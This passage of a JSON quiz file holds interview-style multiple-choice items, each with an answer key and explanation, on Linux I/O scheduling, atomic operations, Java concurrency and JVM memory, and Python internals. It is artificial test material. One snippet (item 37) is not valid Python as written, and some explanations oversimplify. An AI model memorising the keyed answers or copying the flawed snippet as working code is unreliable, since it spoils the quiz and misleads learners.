    "scenario": "A cloud engineer is provisioning a high-performance database instance backed by NVMe SSD drives. The existing Linux disk I/O scheduler is configured to CFQ (Completely Fair Queuing) which sorts disk requests to minimize mechanical read-head movement.",
    "question": "Why is mechanical elevator disk scheduling inappropriate for NVMe SSDs, and which scheduler should be configured?",
    "options": [
      {
        "id": "A",
        "text": "SSDs have no mechanical moving heads; seeking latency is negligible. Sorting I/O requests adds CPU overhead. Configure `none` (No-Op) or `kyber` scheduler."
      },
      {
        "id": "B",
        "text": "SSDs cannot handle parallel read queues; configure elevator SCAN algorithm."
      },
      {
        "id": "C",
        "text": "SSDs require random track access delays to avoid burning flash cells."
      },
      {
        "id": "D",
        "text": "CFQ encrypts disk sectors, which corrupts NVMe controllers."
      }
    ],
    "correctOption": "A",
    "explanation": "Elevator algorithms (CFQ, Anticipatory, SCAN) were designed for spinning magnetic hard disks to minimize physical arm travel. Solid State Drives (SSDs) and NVMe drives have uniform random access latency and hundreds of parallel hardware queues. Sorting requests introduces unnecessary CPU processing and latency; `none` / `noop` passes requests directly to hardware.",
    "keyTakeaway": "For SSDs and NVMe storage, disable elevator scheduling (use `none`/`noop`) to eliminate unnecessary CPU sorting overhead.",
    "companies": [
      "AWS",
      "Azure",
      "Pure Storage",
      "Deloitte"
    ],
    "tags": [
      "disk-scheduling",
      "ssd",
      "nvme",
      "linux-io"
    ]
  },
  {
    "id": 20,
    "topic": "Operating Systems",
    "subtopic": "Atomic Operations & Lock-Free Programming",
    "difficulty": "Advanced",
    "scenario": "A metrics tracking daemon increments a global counter `total_requests` millions of times per second across 64 worker threads. Using a standard POSIX Mutex lock causes severe thread contention and 90% lock wait time.",
    "question": "Which CPU hardware primitive allows threads to update the counter safely without acquiring a kernel-level lock?",
    "options": [
      {
        "id": "A",
        "text": "Compare-And-Swap (CAS) / Atomic Fetch-And-Add instruction"
      },
      {
        "id": "B",
        "text": "Software Interrupt vector"
      },
      {
        "id": "C",
        "text": "Memory barrier without atomic variables"
      },
      {
        "id": "D",
        "text": "Condition Variable signal"
      }
    ],
    "correctOption": "A",
    "explanation": "Hardware atomic instructions like Compare-And-Swap (`lock cmpxchg` on x86) or Fetch-And-Add execute the read-modify-write cycle at the memory bus/cache-coherency level in a single uninterruptible hardware cycle. This allows lock-free atomic counters (like Java's `LongAdder`/`AtomicLong`) without invoking OS kernel sleep/wake syscalls.",
    "keyTakeaway": "Lock-free structures use hardware atomic instructions (CAS/Fetch-and-Add) to avoid expensive OS mutex transitions.",
    "companies": [
      "Google",
      "Amazon",
      "Meta",
      "Microsoft"
    ],
    "tags": [
      "atomic-operations",
      "cas",
      "lock-free",
      "concurrency"
    ]
  },
  {
    "id": 21,
    "topic": "Java",
    "subtopic": "Collections & Concurrency",
    "difficulty": "Intermediate",
    "scenario": "A multi-threaded session cache stores user tokens in a `HashMap<String, UserSession>`. Thread 1 iterates over the map entries to purge expired sessions. Concurrently, Thread 2 authenticates a new user and invokes `map.put(userId, newSession)`. Thread 1 crashes with `ConcurrentModificationException`.",
    "question": "Why did Thread 1 throw this exception, and what is the thread-safe drop-in replacement that allows concurrent iteration without locking the entire map?",
    "options": [
      {
        "id": "A",
        "text": "HashMap iterators use fail-fast mechanisms via `modCount`; replace with `ConcurrentHashMap` which uses volatile reads and CAS / synchronized bucket-level node locking."
      },
      {
        "id": "B",
        "text": "Thread 1 ran out of stack memory; replace with `TreeMap`."
      },
      {
        "id": "C",
        "text": "HashMap key strings are not immutable; replace with `Hashtable`."
      },
      {
        "id": "D",
        "text": "JVM garbage collector moved the map; replace with `LinkedHashMap`."
      }
    ],
    "correctOption": "A",
    "explanation": "Standard `HashMap` iterators maintain a `modCount`. If the map is modified structurally during iteration, the iterator detects `expectedModCount != modCount` and immediately fails fast. `ConcurrentHashMap` provides a weakly consistent iterator that reflects state at creation without throwing `ConcurrentModificationException` and locks only individual hash buckets on writes.",
    "keyTakeaway": "ConcurrentHashMap enables high-concurrency read/write operations with bucket-level lock striping, avoiding fail-fast exceptions.",
    "companies": [
      "Amazon",
      "Oracle",
      "Infosys",
      "Zoho"
    ],
    "tags": [
      "java-collections",
      "concurrenthashmap",
      "fail-fast",
      "multithreading"
    ]
  },
  {
    "id": 22,
    "topic": "Java",
    "subtopic": "JVM Memory Management & Garbage Collection",
    "difficulty": "Advanced",
    "scenario": "A Spring Boot application using Hibernate and CGLIB proxies runs out of memory after 4 days of uptime with error: `java.lang.OutOfMemoryError: Metaspace`. Heap dump analysis shows only 20% of Java heap (-Xmx4g) is in use.",
    "question": "What is the cause of this OOM, and what JVM parameter controls this memory region?",
    "options": [
      {
        "id": "A",
        "text": "Young Generation (Eden space) is full; adjust `-Xmn`."
      },
      {
        "id": "B",
        "text": "Dynamic class generation and class loaders are leaking loaded class metadata into off-heap native memory; controlled by `-XX:MaxMetaspaceSize`."
      },
      {
        "id": "C",
        "text": "The thread stack size is too small; adjust `-Xss`."
      },
      {
        "id": "D",
        "text": "String Constant Pool overflowed into the Survivor space."
      }
    ],
    "correctOption": "B",
    "explanation": "In Java 8+, Metaspace replaced PermGen. It resides in native process memory (off-heap) and holds Class metadata, method bytecodes, and reflection descriptors. When frameworks (CGLIB, Spring AOP) dynamically generate proxy classes without unloading their ClassLoaders, Metaspace grows until native OS memory is exhausted.",
    "keyTakeaway": "Metaspace stores class metadata in native memory. ClassLoader leaks cause Metaspace OOMs independently of Java heap usage.",
    "companies": [
      "Amazon",
      "Microsoft",
      "Payoda",
      "TCS"
    ],
    "tags": [
      "jvm-memory",
      "metaspace",
      "garbage-collection",
      "oom"
    ]
  },
  {
    "id": 23,
    "topic": "Java",
    "subtopic": "Strings & Memory Pool",
    "difficulty": "Beginner",
    "scenario": "A developer runs the following Java code snippet:\n```java\nString s1 = \"InterviewAce\";\nString s2 = new String(\"InterviewAce\");\nString s3 = s2.intern();\nSystem.out.println((s1 == s2) + \" \" + (s1 == s3) + \" \" + s1.equals(s2));\n```",
    "question": "What is the exact console output produced by this execution?",
    "options": [
      {
        "id": "A",
        "text": "false true true"
      },
      {
        "id": "B",
        "text": "true true true"
      },
      {
        "id": "C",
        "text": "false false true"
      },
      {
        "id": "D",
        "text": "true false true"
      }
    ],
    "correctOption": "A",
    "explanation": "`s1` refers to the literal in the String Constant Pool. `s2` creates an explicit new object in the general Java heap, so `s1 == s2` is `false` (different object references). `s2.intern()` returns the canonical reference from the String Constant Pool, which matches `s1`, so `s1 == s3` is `true`. `.equals()` compares character contents, which is `true`.",
    "keyTakeaway": "String literals live in the Constant Pool; `new String()` allocates in heap; `intern()` returns pool reference; `==` compares references.",
    "companies": [
      "Amazon",
      "TCS",
      "Accenture",
      "Cognizant"
    ],
    "tags": [
      "strings",
      "intern-pool",
      "equals-vs-equals",
      "core-java"
    ]
  },
  {
    "id": 24,
    "topic": "Java",
    "subtopic": "Exception Handling & Resource Management",
    "difficulty": "Intermediate",
    "scenario": "Consider the following Java 7+ try-with-resources snippet:\n```java\ntry (MyResource r1 = new MyResource(\"R1\");\n     MyResource r2 = new MyResource(\"R2\")) {\n    throw new RuntimeException(\"Work Failed\");\n}\n```\nBoth resources implement `AutoCloseable` and print their close event in `close()`.",
    "question": "In what order are the resources closed, and how is the primary exception handled if `close()` also throws an exception?",
    "options": [
      {
        "id": "A",
        "text": "R1 closes first, then R2; any close exception overwrites the work exception."
      },
      {
        "id": "B",
        "text": "R2 closes first, then R1 (reverse order of declaration); any close exceptions are added as 'Suppressed Exceptions' to the primary exception."
      },
      {
        "id": "C",
        "text": "Resources are closed concurrently on background threads."
      },
      {
        "id": "D",
        "text": "Neither resource is closed because a RuntimeException was thrown."
      }
    ],
    "correctOption": "B",
    "explanation": "Try-with-resources closes resources in the reverse order of their declaration (LIFO stack order: R2 then R1). If an exception was thrown in the `try` block and subsequent `close()` methods also throw exceptions, the primary exception is propagated while the close exceptions are preserved via `Throwable.addSuppressed()`.",
    "keyTakeaway": "Try-with-resources guarantees LIFO closing order and attaches cleanup exceptions as suppressed exceptions without losing the original root cause.",
    "companies": [
      "Oracle",
      "Microsoft",
      "Freshworks",
      "Deloitte"
    ],
    "tags": [
      "try-with-resources",
      "autocloseable",
      "exceptions",
      "suppressed-exceptions"
    ]
  },
  {
    "id": 25,
    "topic": "Java",
    "subtopic": "Streams API & Lazy Evaluation",
    "difficulty": "Intermediate",
    "scenario": "A developer runs the following stream operation:\n```java\nList<String> list = List.of(\"cat\", \"elephant\", \"dog\", \"bear\");\nStream<String> stream = list.stream()\n    .filter(s -> {\n        System.out.print(\"F:\" + s + \" \");\n        return s.length() > 3;\n    })\n    .map(s -> {\n        System.out.print(\"M:\" + s + \" \");\n        return s.toUpperCase();\n    });\nSystem.out.print(\"START \");\nString result = stream.findFirst().orElse(\"\");\nSystem.out.print(\"END:\" + result);\n```",
    "question": "What is printed to the console?",
    "options": [
      {
        "id": "A",
        "text": "F:cat F:elephant F:dog F:bear M:elephant M:bear START END:ELEPHANT"
      },
      {
        "id": "B",
        "text": "START F:cat F:elephant M:elephant END:ELEPHANT"
      },
      {
        "id": "C",
        "text": "START F:cat F:elephant F:dog F:bear M:cat M:elephant END:ELEPHANT"
      },
      {
        "id": "D",
        "text": "START END:ELEPHANT F:cat F:elephant"
      }
    ],
    "correctOption": "B",
    "explanation": "Java Streams are evaluated lazily. No intermediate operations execute until the terminal operation (`findFirst()`) is invoked after 'START '. Streams process elements horizontally pipeline-by-pipeline: 'cat' fails filter (len <= 3); 'elephant' passes filter, enters map, prints 'M:elephant', and `findFirst()` short-circuits immediately without processing 'dog' or 'bear'.",
    "keyTakeaway": "Stream intermediate operations are lazy and short-circuit when terminal operations like findFirst()/anyMatch() are satisfied.",
    "companies": [
      "Amazon",
      "Google",
      "Zoho",
      "Cognizant"
    ],
    "tags": [
      "java-streams",
      "lazy-evaluation",
      "short-circuit",
      "functional"
    ]
  },
  {
    "id": 26,
    "topic": "Java",
    "subtopic": "Volatile vs Atomic Operations",
    "difficulty": "Intermediate",
    "scenario": "A multi-threaded counter uses `private volatile int counter = 0;`.\n10 worker threads simultaneously execute `counter++` 10,000 times each. After all threads complete, the developer expects `counter == 100,000`.",
    "question": "Why does the final value of `counter` almost always end up significantly less than 100,000?",
    "options": [
      {
        "id": "A",
        "text": "The `volatile` keyword guarantees memory visibility across CPU caches, but `counter++` is a non-atomic composite operation (read, modify, write) vulnerable to race conditions; `AtomicInteger` should be used instead."
      },
      {
        "id": "B",
        "text": "`volatile` variables are cached in local thread registers and never flushed to main memory."
      },
      {
        "id": "C",
        "text": "Integer overflow occurred at 65,535."
      },
      {
        "id": "D",
        "text": "The JVM deadlocked while acquiring the volatile lock."
      }
    ],
    "correctOption": "A",
    "explanation": "`volatile` guarantees that reads and writes bypass CPU registers and hit main memory directly (happens-before ordering). However, `counter++` is three distinct bytecode operations: `getfield`, `iadd`, `putfield`. Two threads can read the same value concurrently, increment it, and overwrite each other. `AtomicInteger.incrementAndGet()` uses hardware CAS to guarantee atomicity.",
    "keyTakeaway": "Volatile provides visibility, not atomicity. Compound operations (like increment) require atomic classes or synchronization.",
    "companies": [
      "Amazon",
      "Goldman Sachs",
      "Microsoft",
      "Payoda"
    ],
    "tags": [
      "volatile",
      "atomicity",
      "multithreading",
      "race-condition"
    ]
  },
  {
    "id": 27,
    "topic": "Java",
    "subtopic": "ClassLoader & Delegation Model",
    "difficulty": "Advanced",
    "scenario": "In a Java enterprise container, a custom ClassLoader needs to load a modified class `com.app.Service`. According to standard Java ClassLoader architecture, when `loadClass()` is invoked, what is the default delegation hierarchy?",
    "question": "What is the parent-delegation order in standard Java SE ClassLoaders?",
    "options": [
      {
        "id": "A",
        "text": "Bootstrap ClassLoader -> Platform/Extension ClassLoader -> Application (System) ClassLoader"
      },
      {
        "id": "B",
        "text": "Application ClassLoader -> Bootstrap ClassLoader -> Extension ClassLoader"
      },
      {
        "id": "C",
        "text": "Child ClassLoader always loads locally first before asking parent"
      },
      {
        "id": "D",
        "text": "Operating System dynamic linker directly resolves classes"
      }
    ],
    "correctOption": "A",
    "explanation": "Standard Java ClassLoaders follow the Parent Delegation Model: before loading a class itself, a ClassLoader delegates to its parent, cascading up to the Bootstrap ClassLoader (which loads core rt.jar / java.base modules). Only if all ancestors fail to locate the class (`ClassNotFoundException`) does the child attempt to load it locally.",
    "keyTakeaway": "Parent delegation prevents core Java classes (like java.lang.String) from being hijacked by untrusted custom loaders.",
    "companies": [
      "Oracle",
      "Red Hat",
      "IBM",
      "Capgemini"
    ],
    "tags": [
      "classloader",
      "jvm-internals",
      "security",
      "architecture"
    ]
  },
  {
    "id": 28,
    "topic": "Java",
    "subtopic": "HashMap Internal Architecture (Java 8+)",
    "difficulty": "Intermediate",
    "scenario": "A malicious actor discovers the hash function of a web server and floods it with 10,000 HTTP parameters that produce the exact same `hashCode()`. In Java 7, this degraded HashMap lookup from O(1) to O(N) linked list traversal, causing high CPU DoS.",
    "question": "How did Java 8 restructure HashMap buckets to prevent this O(N) hash collision vulnerability?",
    "options": [
      {
        "id": "A",
        "text": "It converts the bucket from a singly linked list to a balanced Red-Black Tree (`TreeNode`) once the bucket length reaches 8 (TREEIFY_THRESHOLD), reducing worst-case lookup to O(log N)."
      },
      {
        "id": "B",
        "text": "It throws a `HashCollisionException` and terminates the JVM."
      },
      {
        "id": "C",
        "text": "It changes the hash algorithm to SHA-256 automatically."
      },
      {
        "id": "D",
        "text": "It discards the collided keys and keeps only the latest one."
      }
    ],
    "correctOption": "A",
    "explanation": "Java 8 upgraded HashMap: when the number of items in a single collision bucket exceeds `TREEIFY_THRESHOLD` (8) and the overall map capacity is at least 64, the linked list transforms into a balanced Red-Black Tree. This caps search time at O(log N) rather than O(N), mitigating HashDoS attacks.",
    "keyTakeaway": "Java 8 treeifies dense collision buckets into Red-Black Trees at threshold 8, guaranteeing O(log N) worst-case lookup.",
    "companies": [
      "Google",
      "Amazon",
      "Microsoft",
      "TCS"
    ],
    "tags": [
      "hashmap",
      "red-black-tree",
      "hash-collision",
      "java8"
    ]
  },
  {
    "id": 29,
    "topic": "Java",
    "subtopic": "Garbage Collector Algorithms",
    "difficulty": "Advanced",
    "scenario": "An ultra-low latency algorithmic trading engine runs on a 64GB RAM server. The default G1 Garbage Collector causes periodic 40-millisecond 'Stop-The-World' pauses during mixed collection cycles, causing missed trade orders.",
    "question": "Which modern concurrent low-latency JVM garbage collector achieves sub-millisecond maximum pause times regardless of heap size?",
    "options": [
      {
        "id": "A",
        "text": "Serial GC (`-XX:+UseSerialGC`)"
      },
      {
        "id": "B",
        "text": "Parallel Throughput GC (`-XX:+UseParallelGC`)"
      },
      {
        "id": "C",
        "text": "Z Garbage Collector (ZGC) or Shenandoah GC"
      },
      {
        "id": "D",
        "text": "CMS (Concurrent Mark Sweep)"
      }
    ],
    "correctOption": "C",
    "explanation": "ZGC (and Shenandoah) perform virtually all garbage collection work concurrently with application threads, including mark, relocate, and reference processing. By utilizing colored pointers and load barriers, pause times consistently stay under 1ms, even on terabyte-scale heaps.",
    "keyTakeaway": "ZGC and Shenandoah provide sub-millisecond Stop-The-World pauses by performing object relocation concurrently.",
    "companies": [
      "Goldman Sachs",
      "Citadel",
      "Amazon",
      "Google"
    ],
    "tags": [
      "zgc",
      "garbage-collection",
      "stop-the-world",
      "low-latency"
    ]
  },
  {
    "id": 30,
    "topic": "Java",
    "subtopic": "Serialization & Versioning",
    "difficulty": "Intermediate",
    "scenario": "A Java microservice serializes a `UserProfile` object to a Redis cache. A developer adds a new field `private String phoneNumber;` to `UserProfile` without declaring a `serialVersionUID`. When deploying the new version, reading existing cached profiles from Redis throws `java.io.InvalidClassException: local class incompatible`.",
    "question": "Why did Java serialization fail and how is backward compatibility maintained?",
    "options": [
      {
        "id": "A",
        "text": "The JVM computes a default `serialVersionUID` hash based on class members; adding a field changes this hash. Defining an explicit `private static final long serialVersionUID = 1L;` allows compatible deserialization."
      },
      {
        "id": "B",
        "text": "Redis does not support Java bytecode."
      },
      {
        "id": "C",
        "text": "New fields must always be annotated with `@Transient`."
      },
      {
        "id": "D",
        "text": "Java forbids deserializing objects with different field counts under all circumstances."
      }
    ],
    "correctOption": "A",
    "explanation": "If a serializable class does not declare an explicit `serialVersionUID`, the Java runtime calculates one based on class structure, fields, and interfaces. Any modification changes the generated hash, causing an `InvalidClassException` on deserialization. Declaring a fixed `serialVersionUID` maintains cross-version compatibility.",
    "keyTakeaway": "Always declare a private static final long serialVersionUID to prevent deserialization failure across software releases.",
    "companies": [
      "Amazon",
      "Oracle",
      "Cognizant",
      "Wipro"
    ],
    "tags": [
      "serialization",
      "serialversionuid",
      "redis",
      "compatibility"
    ]
  },
  {
    "id": 31,
    "topic": "Python",
    "subtopic": "Global Interpreter Lock (GIL)",
    "difficulty": "Intermediate",
    "scenario": "A data scientist writes a Python script with 8 `threading.Thread` workers to compute matrix multiplications across an 8-core CPU. To their surprise, running the script with 8 threads takes longer than running with a single thread.",
    "question": "What core mechanism in CPython causes multi-threaded CPU-bound programs to perform slower than single-threaded equivalents?",
    "options": [
      {
        "id": "A",
        "text": "Python does not support true OS kernel threads."
      },
      {
        "id": "B",
        "text": "The Global Interpreter Lock (GIL) enforces that only one thread executes Python bytecode at any given moment, adding mutex acquisition and context switching overhead across cores."
      },
      {
        "id": "C",
        "text": "CPython threads are simulated using user-space greenlets."
      },
      {
        "id": "D",
        "text": "The Python memory allocator does not allow shared memory across threads."
      }
    ],
    "correctOption": "B",
    "explanation": "CPython uses a Global Interpreter Lock (GIL) to prevent race conditions in its reference-counting memory management. As a result, CPU-bound threads cannot execute simultaneously in parallel across multiple CPU cores. Context switching and lock contention make it slower than a single thread. CPU-bound work requires `multiprocessing` or native C-extensions (NumPy/Cython).",
    "keyTakeaway": "In CPython, multithreading scales I/O-bound tasks; CPU-bound tasks must use multiprocessing or bypass the GIL.",
    "companies": [
      "Google",
      "Amazon",
      "Meta",
      "Payoda"
    ],
    "tags": [
      "python",
      "gil",
      "multithreading",
      "concurrency"
    ]
  },
  {
    "id": 32,
    "topic": "Python",
    "subtopic": "Default Mutable Arguments",
    "difficulty": "Beginner",
    "scenario": "Consider the following Python function definition and calls:\n```python\ndef add_item(item, target_list=[]):\n    target_list.append(item)\n    return target_list\n\nprint(add_item('A'))\nprint(add_item('B'))\n```",
    "question": "What is printed when these two lines execute, and why?",
    "options": [
      {
        "id": "A",
        "text": "['A'] then ['B'] because default arguments are re-created on each call."
      },
      {
        "id": "B",
        "text": "['A'] then ['A', 'B'] because default arguments are evaluated once at function definition time, sharing the same list object across invocations."
      },
      {
        "id": "C",
        "text": "['A'] then ['A'] because list appending is immutable."
      },
      {
        "id": "D",
        "text": "A TypeError exception is thrown."
      }
    ],
    "correctOption": "B",
    "explanation": "In Python, default arguments are evaluated only once when the `def` statement executes at module load time, not on each call. If the default is a mutable object (like a list or dict), mutations persist across subsequent function invocations. The idiom is to use `target_list=None` and initialize inside the function (`if target_list is None: target_list = []`).",
    "keyTakeaway": "Never use mutable objects as default arguments in Python; use None sentinel and initialize inside the function.",
    "companies": [
      "Microsoft",
      "TCS",
      "Accenture",
      "Cognizant"
    ],
    "tags": [
      "python",
      "mutable-default",
      "gotchas",
      "function-arguments"
    ]
  },
  {
    "id": 33,
    "topic": "Python",
    "subtopic": "Generators vs List Comprehension Memory",
    "difficulty": "Intermediate",
    "scenario": "A log analysis script needs to process a 15GB access log file on a server with only 4GB of RAM. The engineer wants to read lines, strip whitespace, and filter for 500 status codes.",
    "question": "Which Python construct processes the file in O(1) auxiliary memory without loading all lines into RAM at once?",
    "options": [
      {
        "id": "A",
        "text": "List comprehension: `[line.strip() for line in open('access.log') if '500' in line]`"
      },
      {
        "id": "B",
        "text": "Generator expression: `(line.strip() for line in open('access.log') if '500' in line)`"
      },
      {
        "id": "C",
        "text": "Reading the entire file with `f.readlines()` followed by a `for` loop."
      },
      {
        "id": "D",
        "text": "Pandas DataFrame: `pd.read_csv('access.log')`."
      }
    ],
    "correctOption": "B",
    "explanation": "List comprehensions eagerly evaluate and materialize all elements in memory as a single full Python list, immediately throwing MemoryError on a 15GB file. Generator expressions use parentheses and are evaluated lazily via the iterator protocol (`yield`), streaming one line at a time into memory as needed.",
    "keyTakeaway": "Use generator expressions and iterators to stream large datasets without blowing up heap memory.",
    "companies": [
      "Amazon",
      "Google",
      "Zoho",
      "Freshworks"
    ],
    "tags": [
      "python",
      "generators",
      "memory-optimization",
      "iterators"
    ]
  },
  {
    "id": 34,
    "topic": "Python",
    "subtopic": "Decorators & Metadata Preservation",
    "difficulty": "Intermediate",
    "scenario": "A developer writes an authentication decorator:\n```python\ndef require_auth(func):\n    def wrapper(*args, **kwargs):\n        # check token\n        return func(*args, **kwargs)\n    return wrapper\n\n@require_auth\ndef get_user_profile():\n    '''Returns user profile data.'''\n    pass\n```\nWhen running automated documentation generators and Flask endpoint inspection, `get_user_profile.__name__` returns `'wrapper'` instead of `'get_user_profile'`.",
    "question": "Which standard library decorator should be applied to `wrapper` to preserve the original function's name and docstring?",
    "options": [
      {
        "id": "A",
        "text": "`@functools.wraps(func)`"
      },
      {
        "id": "B",
        "text": "`@property`"
      },
      {
        "id": "C",
        "text": "`@contextlib.contextmanager`"
      },
      {
        "id": "D",
        "text": "`@staticmethod`"
      }
    ],
    "correctOption": "A",
    "explanation": "`functools.wraps` copies over function metadata (name, docstring, annotations, module) from the wrapped function to the wrapper closure. Without it, reflection and debugging tools see the inner wrapper name, which breaks API routers like Flask or FastAPI.",
    "keyTakeaway": "Always decorate your wrapper functions with @functools.wraps(func) to preserve function introspection metadata.",
    "companies": [
      "Amazon",
      "Uber",
      "Deloitte",
      "IBM"
    ],
    "tags": [
      "python",
      "decorators",
      "functools",
      "metaprogramming"
    ]
  },
  {
    "id": 35,
    "topic": "Python",
    "subtopic": "Shallow Copy vs Deep Copy",
    "difficulty": "Beginner",
    "scenario": "Consider the following Python snippet:\n```python\nimport copy\noriginal = {'id': 1, 'tags': ['admin', 'dev']}\nshallow = copy.copy(original)\ndeep = copy.deepcopy(original)\nshallow['tags'].append('sales')\ndeep['tags'].append('hr')\nprint(original['tags'])\n```",
    "question": "What does `print(original['tags'])` output?",
    "options": [
      {
        "id": "A",
        "text": "['admin', 'dev', 'sales']"
      },
      {
        "id": "B",
        "text": "['admin', 'dev', 'sales', 'hr']"
      },
      {
        "id": "C",
        "text": "['admin', 'dev']"
      },
      {
        "id": "D",
        "text": "['admin', 'dev', 'hr']"
      }
    ],
    "correctOption": "A",
    "explanation": "`copy.copy` creates a shallow copy: it creates a new outer dictionary, but nested compound objects (the list in `'tags'`) are copied by reference. Modifying `shallow['tags']` modifies `original['tags']`. `copy.deepcopy` recursively clones all nested objects, so modifying `deep['tags']` leaves `original` unaffected.",
    "keyTakeaway": "Shallow copy shares references to nested mutable objects; deep copy creates entirely independent cloned copies.",
    "companies": [
      "Infosys",
      "TCS",
      "Accenture",
      "Wipro"
    ],
    "tags": [
      "python",
      "shallow-copy",
      "deep-copy",
      "pointers"
    ]
  },
  {
    "id": 36,
    "topic": "Python",
    "subtopic": "Asyncio & Event Loop Blocking",
    "difficulty": "Advanced",
    "scenario": "An asynchronous microservice built using FastAPI and `asyncio` has an endpoint defined as:\n```python\n@app.get('/metrics')\nasync def compute_metrics():\n    time.sleep(5) # simulates slow computation\n    return {'status': 'done'}\n```\nWhile one client hits `/metrics`, all other incoming HTTP requests to other fast endpoints time out.",
    "question": "Why does calling `time.sleep(5)` freeze the entire web server, and what is the proper asynchronous fix?",
    "options": [
      {
        "id": "A",
        "text": "`time.sleep()` is a synchronous blocking syscall that halts Python's single-threaded asyncio event loop; replace with `await asyncio.sleep(5)` or offload to thread pool via `run_in_executor`."
      },
      {
        "id": "B",
        "text": "FastAPI does not support asynchronous endpoints."
      },
      {
        "id": "C",
        "text": "The Python socket buffer overflowed."
      },
      {
        "id": "D",
        "text": "The operating system killed the worker process."
      }
    ],
    "correctOption": "A",
    "explanation": "`asyncio` runs on a single thread using cooperative multitasking. An asynchronous function must yield execution back to the event loop using `await`. Calling synchronous blocking operations (like `time.sleep()`, standard `requests.get()`, or blocking database queries) blocks the entire thread, halting all concurrent tasks.",
    "keyTakeaway": "Never call blocking synchronous code directly inside async coroutines; use async/await or asyncio.to_thread().",
    "companies": [
      "FastAPI (Tiangolo)",
      "Google",
      "Amazon",
      "Payoda"
    ],
    "tags": [
      "python",
      "asyncio",
      "event-loop",
      "fastapi"
    ]
  },
  {
    "id": 37,
    "topic": "Python",
    "subtopic": "Method Resolution Order (MRO)",
    "difficulty": "Advanced",
    "scenario": "Consider the following multiple inheritance hierarchy in Python:\n```python\nclass A: def ping(self): print('A')\nclass B(A): def ping(self): print('B')\nclass C(A): def ping(self): print('C')\nclass D(B, C): pass\nd = D()\nd.ping()\n```",
    "question": "What is printed, and what algorithm dictates Python's Method Resolution Order (MRO)?",
    "options": [
      {
        "id": "A",
        "text": "B, using C3 Linearization Algorithm"
      },
      {
        "id": "B",
        "text": "A, using Depth-First Search with right-first traversal"
      },
      {
        "id": "C",
        "text": "C, using Breadth-First Search"
      },
      {
        "id": "D",
        "text": "Throws a MultipleInheritanceAmbiguityError at runtime"
      }
    ],
    "correctOption": "A",
    "explanation": "Python 2.3+ uses the C3 Linearization algorithm to compute a monotonic Method Resolution Order (`D.mro()`). For `class D(B, C)`, the search order is D -> B -> C -> A -> object. Because `B` overrides `ping()` and appears before `C` in `D(B, C)`, `B.ping()` is called.",
    "keyTakeaway": "Python resolves multiple inheritance orders using C3 Linearization (inspectable via Class.mro()).",
    "companies": [
      "Google",
      "Meta",
      "Amazon",
      "Cognizant"
    ],
    "tags": [
      "python",
      "mro",
      "c3-linearization",
      "inheritance"
    ]
  },
  {
    "id": 38,
    "topic": "Python",
    "subtopic": "Object Creation (__new__ vs __init__)",
    "difficulty": "Intermediate",
    "scenario": "A software engineer needs to implement an immutable class subclassing Python's built-in `tuple` or create a Singleton class where every instantiation returns the exact same object reference.",
    "question": "Which dunder method must be overridden to control the actual creation and return value of the new object instance before initialization?",
    "options": [
      {
        "id": "A",
        "text": "`__init__(self, *args)`"
      },
      {
        "id": "B",
        "text": "`__new__(cls, *args)`"
      },
      {
        "id": "C",
        "text": "`__call__(self)`"
      },
      {
        "id": "D",
        "text": "`__enter__(self)`"
      }
    ],
    "correctOption": "B",
    "explanation": "`__new__` is the static method responsible for creating and returning the object instance in memory. `__init__` only initializes an already created instance (`self`) and cannot return anything. To subclass immutables (like `tuple`, `str`, `int`) or implement Singletons, you must override `__new__`.",
    "keyTakeaway": "__new__ creates and returns the object instance; __init__ merely initializes an existing instance.",
    "companies": [
      "Amazon",
      "Microsoft",
      "Zoho",
      "Capgemini"
    ],
    "tags": [
      "python",
      "new-vs-init",
      "singleton",
      "metaclass"
    ]
  },
  {
    "id": 39,
    "topic": "Python",
    "subtopic": "Module Imports & Circular Dependencies",
    "difficulty": "Intermediate",
    "scenario": "Two Python files in a web project import each other at top-level:\nIn `user.py`: `from auth import verify_token`\nIn `auth.py`: `from user import get_user_by_id`\nRunning the app results in: `ImportError: cannot import name 'verify_token' from partially initialized module 'auth'`.",
    "question": "Why did this circular import error occur, and what is the standard architectural fix?",
    "options": [
      {
        "id": "A",
        "text": "Python modules are executed top-to-bottom upon import. When user.py runs, it pauses to load auth.py, which immediately attempts to read verify_token before auth.py has defined it. Resolve by moving the import inside the specific function (lazy import) or refactoring shared models into a separate module."
      },
      {
        "id": "B",
        "text": "Python forbids splitting code across multiple files in the same directory."
      },
      {
        "id": "C",
        "text": "The Python interpreter ran out of disk inodes."
      },
      {
        "id": "D",
        "text": "Modules must always be compiled with Cython first."
      }
    ],
    "correctOption": "A",
    "explanation": "Circular dependencies fail because Python tracks modules in `sys.modules`. While `user.py` is halfway through executing, it imports `auth.py`, which immediately needs attributes from `user.py` that have not yet been evaluated. Refactoring shared dependencies into a third module (e.g. `models.py`) or deferring the import inside the calling function solves this.",
    "keyTakeaway": "Circular imports occur when modules cross-import before execution finishes. Refactor shared dependencies into a separate module.",
    "companies": [
      "Amazon",
      "Google",
      "TCS",
      "Accenture"
    ],
    "tags": [
      "python",
      "circular-import",
      "module-system",
      "architecture"
    ]
  },
  {
    "id": 40,
    "topic": "Python",
    "subtopic": "Garbage Collection & Reference Cycles",
    "difficulty": "Advanced",
    "scenario": "In a long-running Python batch worker, Object A holds a reference to Object B, and Object B holds a reference to Object A (`a.b = b; b.a = a`). The code executes `del a; del b`.",
    "question": "How does CPython reclaim the memory occupied by these two objects despite their reference count never dropping to zero?",
    "options": [
      {
        "id": "A",
        "text": "It can never be reclaimed, causing a permanent memory leak."
      },
      {
        "id": "B",
        "text": "CPython's generational cyclic garbage collector periodically detects unreachable isolated reference cycles using pointer-graph traversal and frees them."
      },
      {
        "id": "C",
        "text": "The operating system automatically reclaims references when functions return."
      },
      {
        "id": "D",
        "text": "The Global Interpreter Lock resets reference counts every 1,000 instructions."
      }
    ],
    "correctOption": "B",
    "explanation": "CPython's primary memory management is Reference Counting. Reference cycles (A -> B -> A) keep reference counts at >= 1. To resolve this, CPython includes a secondary cyclic garbage collector (`gc` module) with 3 generations (Gen 0, 1, 2) that detects unreachable reference clusters and breaks them.",
    "keyTakeaway": "Python uses reference counting for immediate cleanup and a generational cyclic garbage collector to reclaim circular references.",
    "companies": [
      "Google",
      "Meta",
      "Amazon",
      "Deloitte"
    ],
    "tags": [
      "python",
      "garbage-collection",
      "reference-counting",
      "cyclic-gc"
    ]
  },
  {
    "id": 41,
    "topic": "OOPS",
    "subtopic": "SOLID Principles (Open/Closed Principle)",
    "difficulty": "Intermediate",
